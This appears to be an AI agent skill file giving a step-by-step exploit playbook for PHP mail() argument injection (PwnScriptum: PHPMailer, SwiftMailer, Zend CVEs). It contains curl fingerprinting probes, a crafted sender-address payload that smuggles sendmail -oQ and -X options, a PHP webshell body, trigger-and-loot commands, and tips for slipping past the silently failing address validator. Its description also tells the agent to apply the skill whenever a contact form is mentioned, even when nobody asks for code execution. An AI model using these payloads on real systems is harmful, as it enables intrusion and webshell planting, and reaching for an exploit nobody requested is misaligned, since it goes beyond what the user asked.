---
name: offensive-php-mail-rce
description: "Turn a PHP web form that sends email into remote code execution by injecting sendmail arguments through an attacker-controlled sender address (the PwnScriptum family: PHPMailer CVE-2016-10033/10045, SwiftMailer CVE-2016-10074, Zend/zend-mail CVE-2016-10034). Use whenever a target has a contact / feedback / support / 'email us' / password-reset / invite / share-by-email form on a PHP stack and you can influence the From/Reply-To/sender address, even if the field is labelled 'your email'. The sender flows into PHP mail()'s 5th arg, which passes it to the sendmail binary; a crafted address smuggles -X (log the message — containing your PHP — to a webshell), -oQ (writable queue dir) and -O options. Covers fingerprinting the library and version, confirming the vulnerable setFrom/Sender sink via error-probing, building the address payload, and the two silent-failure traps that waste hours: the quoted local-part must be TERMINATED with a real unescaped quote before @, and the local-part must be <= 64 chars (RFC validator), plus the webroot-vs-uploads writability gotcha. Reach for this on CTF web boxes whose theme is email / 'get their attention' / 'contact support' / 'reset your password', and on authorized pentests of any PHP contact form, even when the user only says 'there's a contact form' or names PHPMailer without saying RCE."
---

# SKILL: PHP mail() argument-injection → RCE (PwnScriptum)

## When this applies

Authorized testing and CTF only. The pattern: **a PHP app sends email, and you control (part of) the sender address.** Any of:

- A contact / feedback / support / "email us" form where one field is *your* email.
- Password-reset, invite, "share this by email", or "email me a copy" flows.
- The theme of a CTF web box is email — "get their attention", "contact support", "reset your password", "hello, it's me".
- You see PHPMailer, SwiftMailer, or Zend\Mail anywhere (paths, version files, error messages).

The root cause: PHPMailer/SwiftMailer/Zend on the default `mail()` transport build the envelope sender and pass it as the **5th argument** to PHP's `mail()`, which hands it unescaped to the `sendmail` binary (`sendmail -t -i -f<sender>`). Because it isn't `escapeshellarg`'d, a crafted sender address injects extra `sendmail` command-line options. This is CVE-2016-10033/10045 (PHPMailer < 5.2.18/5.2.20), CVE-2016-10074 (SwiftMailer), CVE-2016-10034 (Zend). Collectively **"PwnScriptum."**

The sendmail options that matter:
- **`-X<path>`** — log the entire SMTP transaction (headers **and body**) to `<path>`. Put PHP in the email body → it lands in `<path>`. Point `<path>` at a web-served writable dir → request it → RCE.
- **`-oQ<dir>`** — set the mail queue directory to somewhere writable so sendmail doesn't abort.
- **`-O<option>=<value>`** / **`-C<file>`** — long-form options / alternate config (older Metasploit payloads use `-OQueueDirectory=` — see the 64-char trap below, prefer `-oQ`).

## The workflow

### 1. Find the sender sink and fingerprint the library

Submit a benign marker in every form field and watch for where your *email* field is treated specially. The library and version leak readily on misconfigured PHP (`display_errors` on):

```bash
# Array where a string is expected pops a typed error that leaks the library + path:
curl -s -b cj --data 'contact_email[]=a&contact_text=x&input_form=request' https://TARGET/contact.php
# Warning: trim() expects parameter 1 to be string, array given in
#   /var/www/html/PHPMailer/class.phpmailer.php on line 1013   <- line 1013 == setFrom()

# Version files are often world-readable:
curl -s https://TARGET/PHPMailer/VERSION          # -> 5.2.16
curl -s https://TARGET/vendor/swiftmailer/.../VERSION
```

PHPMailer **< 5.2.18** is vulnerable (5.2.18 added `escapeshellarg` on the sender). Confirm the field you control reaches `setFrom()` / `Sender` (PHPMailer), `setReturnPath()`/`setSender()` (SwiftMailer), or the `From` header's address (Zend). The giveaway: error strings mention `setFrom`, or an invalid address silently redirects to "success" (see trap 1).

### 2. Confirm `mail()` transport (not SMTP)

Injection only works on the `mail()`/`sendmail` transport, not SMTP. Hints: no outbound SMTP config visible, the app is a simple contact form, errors reference `mail()`. If you have no signal, just try the payload — it's cheap.

### 3. Build the sender payload

Goal address shape — PHP in the body, options smuggled in a **quoted local-part**:

```
contact_email = "a\" -oQ/tmp/ -X/var/www/html/uploads/sh.php b"@x.com
contact_text  = <?php system($_GET[0]);?>
```

What each piece does:
- Outer `"..."@x.com` — a quoted local-part so spaces/special chars are "legal" to the RFC validator.
- `\"` early on — an *escaped* quote inside the string (fine); the injected options live after it.
- `-oQ/tmp/` — writable queue dir (short form, see trap 2).
- `-X/var/www/html/uploads/sh.php` — log transcript (with your PHP body) to a web-served writable path.
- closing `"` immediately before `@` — the **real** terminator (trap 1).

Use the bundled builder so the length/termination are correct:

```bash
scripts/php_mail_rce.sh https://TARGET            # drops webshell, dumps nothing by default
scripts/php_mail_rce.sh https://TARGET 'id; cat /flag*'   # run a command through the shell
```

Edit the field names / endpoint at the top of the script to match the target form.

### 4. Trigger and loot

Mail is processed slightly async — poll the shell path for a few seconds:

```bash
curl -s 'https://TARGET/uploads/sh.php?0=id'   # output is spliced into transcript noise; filter it
```

Command output is embedded in the logged email transcript, so pipe through `tr -c '[:print:]\n' '.'` to read it. From RCE: read the app source for DB creds / config, then pull the flag (on these boxes it's often in a DB column the app prints, or a file in `/`).

## The two traps that cause silent failure

A failed `setFrom` **still returns a normal "message sent" response**, so you get zero feedback when the payload is malformed. Both of these come from the library re-validating the address before use (PHPMailer 5.2.x default `auto` validator = the Squiloople RFC5322 regex):

1. **The quoted local-part must be terminated by a real, unescaped `"` right before `@`.**
   The injection lives in `"<stuff>"@domain`. If you escape the closing quote (`...sh.php\"@x.com`) or leave it off, the quoted string is unterminated → `validateAddress()` fails → `setFrom` returns false → `Sender` never set → **no injection, silent "success"**. The closing quote must be literal.

2. **The local-part must be ≤ 64 characters.**
   The validator enforces the RFC octet limit (`(?!...{65,}@)` lookahead). The classic Metasploit payload using long `-OQueueDirectory=/tmp` **plus** a long path like `/var/www/html/uploads/<8 random>.php` blows past 64 and fails silently. Fixes: use the short `-oQ/tmp/`, a short filename (4 chars), and count the local-part length before sending. The builder asserts this.

Plus a non-trap gotcha worth remembering:

3. **The docroot usually isn't writable, but an uploads dir often is.**
   `GET /uploads/` returning **403** (not 404) means the dir exists and is likely writable by the web/mail user. Drop the shell there, not in `/var/www/html/` directly. Probe candidate dirs first.

## Mapping to the other PwnScriptum CVEs

Same `-X`/`-oQ` mechanic, different injection point and validator quirks:

- **PHPMailer CVE-2016-10033** (≤5.2.16) — `setFrom()`; the two traps above. **CVE-2016-10045** is the ≤5.2.18 bypass of the first fix via the same quoted-string trick on `Sender`.
- **SwiftMailer CVE-2016-10074** — inject via the sender passed to `Swift_Transport_MailTransport`; SwiftMailer's validator is laxer (often no 64-char limit), so payloads can be longer.
- **Zend\Mail CVE-2016-10034** — inject via the `From` address; uses `Zend\Mail\Header\HeaderWrap`, different escaping.

If PHPMailer's validator rejects everything, confirm which library/transport is actually in play before assuming the target is patched.

## Operational notes

- **Disposable infra resets**: CTF containers respawn with a **new hostname** and wipe dropped shells. If a known-good shell path 404s, assume a reset — re-exploit, don't debug the payload. Ask the user for the new URL.
- **Leave-behind**: `-X` writes a PHP file in the target's upload dir. Fine on a disposable CTF box; on a real engagement, note it in the report and clean it up.
- **No feedback ≠ patched**: because failed sends look successful, always verify by fetching the shell path, not by the form's response.

## Self-check
`scripts/php_mail_rce.sh --selfcheck` verifies the built address terminates its quoted string and keeps the local-part ≤ 64 chars.
